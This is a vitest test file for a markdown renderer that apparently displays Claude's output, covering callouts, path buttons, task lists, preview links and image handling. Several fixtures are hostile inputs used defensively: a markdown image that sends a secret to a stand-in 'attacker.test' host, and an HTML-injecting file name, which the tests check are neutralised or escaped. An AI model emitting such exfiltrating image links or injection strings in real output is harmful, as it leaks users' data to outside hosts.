import { describe, expect, it } from 'vitest'
import { markdown, renderInline, renderSegments } from '../markdown'

describe('renderSegments', () => {
  it('should cut the text around a callout', () => {
    const text = 'Erledigt.\n\n> [!warning] Achtung\n> Server neu gestartet.\n\nDanach mehr.'
    expect(renderSegments(text)).toEqual([
      { kind: 'markdown', html: '<p>Erledigt.</p>\n' },
      {
        kind: 'callout',
        callout: {
          kind: 'warning',
          title: 'Achtung',
          body: 'Server neu gestartet.',
          isFolded: false
        },
        html: '<p>Server neu gestartet.</p>\n'
      },
      { kind: 'markdown', html: '<p>Danach mehr.</p>\n' }
    ])
  })

  it('should keep text without callouts as one piece', () => {
    expect(renderSegments('Nur Text.\n\n> Ein Zitat')).toEqual([
      {
        kind: 'markdown',
        html: '<p>Nur Text.</p>\n<blockquote>\n<p>Ein Zitat</p>\n</blockquote>\n'
      }
    ])
  })

  describe('path buttons', () => {
    const text = '`C:\\me` und `npm test`\n[`C:\\link`](https://a.dev)\n> [!todo] Offen\n> `D:\\x`'
    const htmlOf = (pathSystem: 'Windows' | null) =>
      renderSegments(text, pathSystem)
        .map((segment) => segment.html)
        .join('')

    it('should make absolute paths in backticks buttons, also in callouts, not in links', () => {
      expect(htmlOf('Windows').match(/data-path="[^"]+"/g)).toEqual([
        'data-path="C:\\me"',
        'data-path="D:\\x"'
      ])
    })

    it('should leave paths as code without a system', () => {
      expect(htmlOf(null)).not.toContain('data-path')
    })
  })

  it('should leave a callout inside a code block as text', () => {
    const segments = renderSegments('```md\n> [!question] Frage\n```')
    expect(segments.map((segment) => segment.kind)).toEqual(['markdown'])
  })

  it('should split two callouts that follow each other', () => {
    const kinds = renderSegments('> [!todo] Offen\n> - a\n\n> [!question]\n> Und?').map(
      (segment) => (segment.kind === 'callout' ? segment.callout.kind : segment.kind)
    )
    expect(kinds).toEqual(['todo', 'question'])
  })

  it('should resolve a reference link whose definition stands after a callout', () => {
    const text = 'Siehe [PR][1].\n\n> [!tip] Vorschlag\n> Mergen?\n\n[1]: https://x.test'
    expect(renderSegments(text)).toEqual([
      { kind: 'markdown', html: '<p>Siehe <a href="https://x.test">PR</a>.</p>\n' },
      expect.objectContaining({ kind: 'callout', html: '<p>Mergen?</p>\n' })
    ])
  })

  it('should find a callout in text with carriage-return line ends', () => {
    const kinds = renderSegments('Text\r\rmehr\r\n\r\n> [!warning]\r\n> Achtung').map(
      (segment) => segment.kind
    )
    expect(kinds).toEqual(['markdown', 'callout'])
  })
})

describe('markdown', () => {
  it('should wrap a table in its own scrolling frame', () => {
    const html = markdown.render('| A | B |\n| - | - |\n| 1 | 2 |')
    expect(html.startsWith('<div class="md-table"><table>')).toBe(true)
    expect(html.trimEnd().endsWith('</table>\n</div>')).toBe(true)
  })

  it('should turn task list markers into read-only checkboxes', () => {
    expect(markdown.render('- [x] Build\n- [ ] Merge')).toBe(
      '<ul>\n' +
        '<li class="task-item"><input type="checkbox" disabled checked class="task-check"> Build</li>\n' +
        '<li class="task-item"><input type="checkbox" disabled class="task-check"> Merge</li>\n' +
        '</ul>\n'
    )
  })

  it('should keep escaping html Claude wrote inside a task item', () => {
    expect(markdown.render('- [ ] <b>bold</b>')).toContain('&lt;b&gt;bold&lt;/b&gt;')
  })

  it('should leave plain list items alone', () => {
    expect(markdown.render('- [link](https://a.dev)')).toBe(
      '<ul>\n<li><a href="https://a.dev">link</a></li>\n</ul>\n'
    )
  })

  it('should put an open-in-preview button after a link to a local page', () => {
    const html = markdown.render('Siehe [Kalender](http://localhost:5173/kalender).')
    const button = /<\/a><button type="button" class="preview-link" data-preview="([^"]+)"/.exec(
      html
    )
    expect(button?.[1]).toBe('http://localhost:5173/kalender')
  })

  it('should give a bare localhost address the button too', () => {
    expect(markdown.render('http://127.0.0.1:1483/').match(/data-preview="[^"]+"/g)).toEqual([
      'data-preview="http://127.0.0.1:1483/"'
    ])
  })

  it('should leave a link without an address without the button', () => {
    expect(markdown.render('[leer]()')).not.toContain('data-preview')
  })

  it('should leave links to other hosts without the button', () => {
    expect(markdown.render('[Doku](https://vuejs.org)')).toBe(
      '<p><a href="https://vuejs.org">Doku</a></p>\n'
    )
  })
})

describe('renderInline', () => {
  it('should render bold, code and links without a paragraph around them', () => {
    expect(renderInline('**Fix** `a.ts` see https://x.dev')).toBe(
      '<strong>Fix</strong> <code>a.ts</code> see <a href="https://x.dev">https://x.dev</a>'
    )
  })

  it('should escape HTML Claude wrote', () => {
    expect(renderInline('<b>hi</b>')).toBe('&lt;b&gt;hi&lt;/b&gt;')
  })
})

describe('local images', () => {
  const placeOf = (path: string, label: string) =>
    `<span data-image="${path}" data-label="${label}"></span>`

  it('should leave a place for a file embedded like in Obsidian, one per line', () => {
    expect(markdown.render('![[render_1x3_a.png]]\n![[out/b c.JPG|Seite]]')).toBe(
      `<p>${placeOf('render_1x3_a.png', 'render_1x3_a.png')}<br>\n${placeOf('out/b c.JPG', 'Seite')}</p>\n`
    )
  })

  it('should leave a place for a markdown image that names a file', () => {
    expect(markdown.render('![Schale](C:\\me\\out\\a.png)')).toBe(
      `<p>${placeOf('C:\\me\\out\\a.png', 'Schale')}</p>\n`
    )
  })

  it('should leave one inside a callout too', () => {
    const [segment] = renderSegments('> [!preview] So siehst du es\n> ![[a.png]]')
    expect(segment?.html).toBe(`<p>${placeOf('a.png', 'a.png')}</p>\n`)
  })

  it('should keep other embeds, code and web addresses as they were', () => {
    expect(markdown.render('![[note.md]]')).toBe('<p>![[note.md]]</p>\n')
    expect(markdown.render('`![[a.png]]`')).toBe('<p><code>![[a.png]]</code></p>\n')
    expect(markdown.render('![a](//attacker.test/a.png)')).toBe(
      '<p><a href="//attacker.test/a.png">a</a></p>\n'
    )
  })

  it('should escape what Claude wrote into the place', () => {
    expect(markdown.render('![[a"><b>.png]]')).toBe(
      `<p>${placeOf('a&quot;&gt;&lt;b&gt;.png', 'a&quot;&gt;&lt;b&gt;.png')}</p>\n`
    )
  })
})

describe('images', () => {
  it('should turn a remote image into a link that loads nothing by itself', () => {
    expect(markdown.render('![Key](https://attacker.test/?k=secret)')).toBe(
      '<p><a href="https://attacker.test/?k=secret">Key</a></p>\n'
    )
  })

  it('should name a link without alt text after its address', () => {
    expect(renderInline('![](http://x.test/a.png)')).toBe(
      '<a href="http://x.test/a.png">http://x.test/a.png</a>'
    )
  })

  it('should keep only the text of an image inside a link', () => {
    expect(renderInline('[![CI](https://x.test/badge.svg)](https://x.test)')).toBe(
      '<a href="https://x.test">CI</a>'
    )
  })

  it('should keep an image that carries its own bytes', () => {
    expect(renderInline('![dot](data:image/png;base64,AAAA)')).toBe(
      '<img src="data:image/png;base64,AAAA" alt="dot">'
    )
  })

  it('should escape the alt text', () => {
    expect(renderInline('![<b>](https://x.test/a.png)')).toBe(
      '<a href="https://x.test/a.png">&lt;b&gt;</a>'
    )
  })
})
